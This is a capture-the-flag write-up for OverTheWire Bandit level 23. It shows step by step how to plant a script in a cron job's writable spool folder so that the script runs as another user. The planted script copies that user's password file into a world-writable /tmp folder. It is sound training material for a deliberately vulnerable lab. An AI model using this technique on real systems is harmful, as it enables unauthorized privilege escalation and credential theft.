# OverTheWire: Bandit Lvl 23 (Linux): Bandit (2026)

| Field      | Value |
|------------|-------|
| Platform   | OverTheWire |
| Event      | Bandit |
| Date       | 2026-12 |
| Category   | Linux |
| Difficulty | Medium |
| Points     | N/A |
| Solves     | 0 |
| Author     | OverTheWire |
| Solved by  | leeadrian841 |
| Status     | Solved |
| Tags       | Linux, cron, Privilege Escalation, Bash Scripting, File Permissions |

## TL;DR
Code execution through a writable cron drop folder: a job running as *bandit24* executes every *bandit23*-owned script left in `/var/spool/bandit24/foo`, then deletes it. Dropping a script there that copies *bandit24*'s password to a world-writable file in `/tmp` reads a password I otherwise can't.

## Challenge
> A program is running automatically at regular intervals from cron, the time-based job scheduler. Look in /etc/cron.d/ for the configuration and see what command is being executed.
> NOTE: This level requires you to create your own first shell-script. This is a very big step and you should be proud of yourself when you beat this level!
> NOTE: Keep in mind that your shell script is removed once executed, so you may want to keep a copy around…

- Files: `/etc/cron.d/cronjob_bandit24`, `/usr/bin/cronjob_bandit24.sh`
- Service: `bandit23@bandit.labs.overthewire.org:2220` (online)

## First look
This is the third cron level, but it flips the pattern. Levels 21 and 22 left a password in a file for me to read. This one runs **my** script as bandit24, so instead of reading output, I write the code that reads the password.

Reading the script `/usr/bin/cronjob_bandit24.sh` shows what it does every minute:

```bash
bandit23@bandit:/usr/bin$ head -n -0 cronjob_bandit24.sh
#!/bin/bash

shopt -s nullglob

myname=$(whoami)

cd /var/spool/"$myname"/foo || exit
echo "Executing and deleting all scripts in /var/spool/$myname/foo:"
for i in * .*;
do
    if [ "$i" != "." ] && [ "$i" != ".." ];
    then
        echo "Handling $i"
        owner="$(stat --format "%U" "./$i")"
        if [ "${owner}" = "bandit23" ] && [ -f "$i" ]; then
            timeout -s 9 60 "./$i"
        fi
        rm -rf "./$i"
    fi
done
```

The job runs as *bandit24* so for every file in `/var/spool/bandit24/foo` that is **owned by bandit23**, it runs that file as *bandit24* and then deletes it. As a current user for *bandit23*, a script I drop there passes the owner check and runs with *bandit24*'s permissions.

### Theory
- **`$(whoami)` inside the script:** `whoami` returns the user the script runs *as*, not the user who wrote it. The cron job runs as bandit24, so `$myname` is *bandit24* and the folder it scans is `/var/spool/bandit24/foo`, not *bandit23*.
- **The drop folder:** a directory where a privileged job runs whatever it finds. If an unprivileged user can write to it, they can run code as the job's user. That is the whole weakness.
- **Directory permissions for cross-user writes:** creating a file *inside* a directory needs write and execute permission **on that directory**. For *bandit24* to write its output into my folder, the folder must let *bandit24* in.
- **`/tmp` sticky bit (`1733`):** anyone can enter `/tmp` and read a file whose exact name they know, but cannot list it. That's why output goes to `/tmp` and both users can reach it.

## Dead ends
- Copying the script to `/var/spool/bandit23/foo`: `cp` failed with "No such file or directory" -> I read the script as myself and assumed `$myname` was *bandit23*. The job runs as *bandit24*, so `$myname` is *bandit24* and the real folder is `/var/spool/bandit24/foo`. The lesson: resolve a privileged script's variables as the user it runs as, not as you.
- Using `mktemp -d` for the working folder: the cron job never wrote `password.txt` into it -> `mktemp -d` creates the folder with mode `700` (owner only). *bandit24* has no write or execute permission on a `700` folder, so its redirect into the folder silently fails. A plain `mkdir` plus `chmod 777` leaves it open for *bandit24* to write.
- Trying to `cd` into the `/tmp` hash file from Level 22, and `ls /tmp`: `cd` said "Not a directory" and `ls` said "Permission denied" -> the target is a file, not a folder, and `/tmp`'s sticky bit blocks listing. Use `cat` with the full path instead of exploring.

## Solution
### Step 1: Make a working folder in `/tmp` that bandit24 can write to
I need a known place that *bandit24* can write to and I can read. `/tmp` is world-writable, so I made a folder there and opened its permissions fully. `700` from `mktemp -d` would lock bandit24 out, so I used `mkdir` and `chmod 777`.

```bash
bandit23@bandit:~$ mkdir -p /tmp/adrian23
bandit23@bandit:~$ chmod -R 777 /tmp/adrian23
```

### Step 2: Write the script that will run as bandit24
When the cron job runs this as *bandit24*, `cat /etc/bandit_pass/bandit24` succeeds, because *bandit24* can read its own password. It writes the password into my folder, and `chmod 666` makes that output readable by me. The quoted `'EOF'` stops my shell expanding anything inside the here-document.

```bash
bandit23@bandit:~$ cat > /tmp/adrian23/getpass.sh << 'EOF'
#!/bin/bash
cat /etc/bandit_pass/bandit24 > /tmp/adrian23/password.txt
chmod 666 /tmp/adrian23/password.txt
EOF
bandit23@bandit:~$ chmod -R 777 /tmp/adrian23
```

### Step 3: Drop the script in the folder the cron job scans
The job scans `/var/spool/bandit24/foo` (because `$myname` is *bandit24*), and runs only files owned by *bandit23*. I **copy** the script in, not move it, so my master copy survives when the job deletes the planted one.

```bash
bandit23@bandit:~$ cp /tmp/adrian23/getpass.sh /var/spool/bandit24/foo/
```

### Step 4: Wait for the job to run, then read the password
The job runs about every minute. Until it fires, `password.txt` does not exist, so I waited and then read it.

```bash
bandit23@bandit:~$ cat /tmp/adrian23/password.txt
{Password for bandit24}
```

## Flag
`Password for bandit24`

## Lessons learned
- Resolve a privileged script's variables as the user it runs as. `$(whoami)` in the cron job is *bandit24*, not me, which decides the real folder path.
- Directory permissions, not file permissions, govern who can create files inside. A `700` folder from `mktemp -d` blocks every other user, which is why bandit24 couldn't write there.
- A cron job that runs scripts from a folder an unprivileged user can write to is a privilege escalation path. Drop a script, wait one cycle, run as the job's user.
- Keep a master copy of a planted script: the job deletes whatever it executes.
- This is the same insecure-permissions weakness (CWE-732) as the whole cron trilogy, seen from the attacker's side. The loose permissions I needed to make it work are exactly what an auditor flags to prevent it (MITRE ATT&CK T1053.003, Scheduled Task/Job: Cron).

## References
- [cron](https://man7.org/linux/man-pages/man8/cron.8.html)
- [chmod and permission bits](https://man7.org/linux/man-pages/man1/chmod.1.html)
- [mktemp](https://man7.org/linux/man-pages/man1/mktemp.1.html)
- [Bash here-documents](https://www.gnu.org/software/bash/manual/html_node/Redirections.html)
- [CWE-732: Incorrect Permission Assignment for Critical Resource](https://cwe.mitre.org/data/definitions/732.html)
- [MITRE ATT&CK T1053.003: Cron](https://attack.mitre.org/techniques/T1053/003/)
